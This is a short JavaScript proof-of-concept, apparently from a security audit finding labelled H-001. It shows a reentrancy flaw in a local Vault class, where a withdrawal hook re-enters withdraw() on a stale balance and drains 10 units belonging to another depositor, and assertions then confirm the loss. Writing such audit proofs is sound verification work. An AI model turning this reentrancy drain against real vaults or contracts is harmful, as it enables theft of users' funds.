// H-001 PoC - reentrancy drains part of the vault.
// Run: node KANIT/H-001/poc.js
const assert = require("assert");
const { Vault } = require("../../target/vault.js");

const vault = new Vault();
const received = { attacker: 0n, victim: 0n };

vault.deposit("victim", 100n);
vault.deposit("attacker", 10n);

let reentered = false;
vault.hook = (user, amount) => {
  if (user === "attacker" && !reentered) {
    reentered = true;
    const second = vault.withdraw("attacker", 10n); // stale balance
    received.attacker += second;
  }
};

const first = vault.withdraw("attacker", 10n);
received.attacker += first;

const attackerBalance = vault.balances.get("attacker") || 0n;
const victimBalance = vault.balances.get("victim") || 0n;
const attackerGain = received.attacker - 10n;
const victimShortfall = victimBalance - vault.total;

console.log("attacker deposited: 10");
console.log("attacker received:", received.attacker.toString());
console.log("attacker gain:", attackerGain.toString());
console.log("victim claim:", victimBalance.toString());
console.log("vault total:", vault.total.toString());
console.log("victim shortfall:", victimShortfall.toString());

assert.strictEqual(reentered, true, "reentrancy not triggered");
assert.strictEqual(attackerGain, 10n, "attacker gain is not 10");
assert.strictEqual(victimShortfall, 10n, "victim shortfall is not 10");
assert.strictEqual(attackerBalance, 0n, "attacker balance is not zero");
assert.strictEqual(victimBalance, 100n, "victim balance is not 100");

console.log("PASS: H-001 verified");
